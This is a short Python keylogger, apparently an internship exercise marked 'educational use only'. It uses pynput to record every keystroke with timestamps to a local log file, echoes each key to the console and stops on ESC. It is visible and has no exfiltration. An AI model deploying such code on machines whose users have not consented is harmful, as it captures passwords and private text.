from pynput import keyboard
import logging
import os

LOG_FILE = "keystrokes_log.txt"

logging.basicConfig(
    filename=LOG_FILE,
    level=logging.DEBUG,
    format="%(asctime)s  %(message)s",
    datefmt="%Y-%m-%d %H:%M:%S"
)

def on_press(key):
    try:
        logging.info(f"Key pressed : {key.char!r}")
        print(f"[KEY] {key.char!r}")
    except AttributeError:
        logging.info(f"Special key : {key}")
        print(f"[SPECIAL] {key}")

def on_release(key):
    if key == keyboard.Key.esc:
        logging.info("=== Key logger stopped (ESC pressed) ===")
        print("\n[INFO] ESC detected – stopping key logger.")
        return False

if __name__ == "__main__":
    print("=" * 55)
    print("  KEY LOGGER  –  Arch Technologies Internship")
    print("  Educational use ONLY – Press ESC to stop")
    print("=" * 55)

    logging.info("=== Key logger started ===")

    with keyboard.Listener(on_press=on_press,
                            on_release=on_release) as listener:
        listener.join()

    print(f"[INFO] Log saved to: {os.path.abspath(LOG_FILE)}")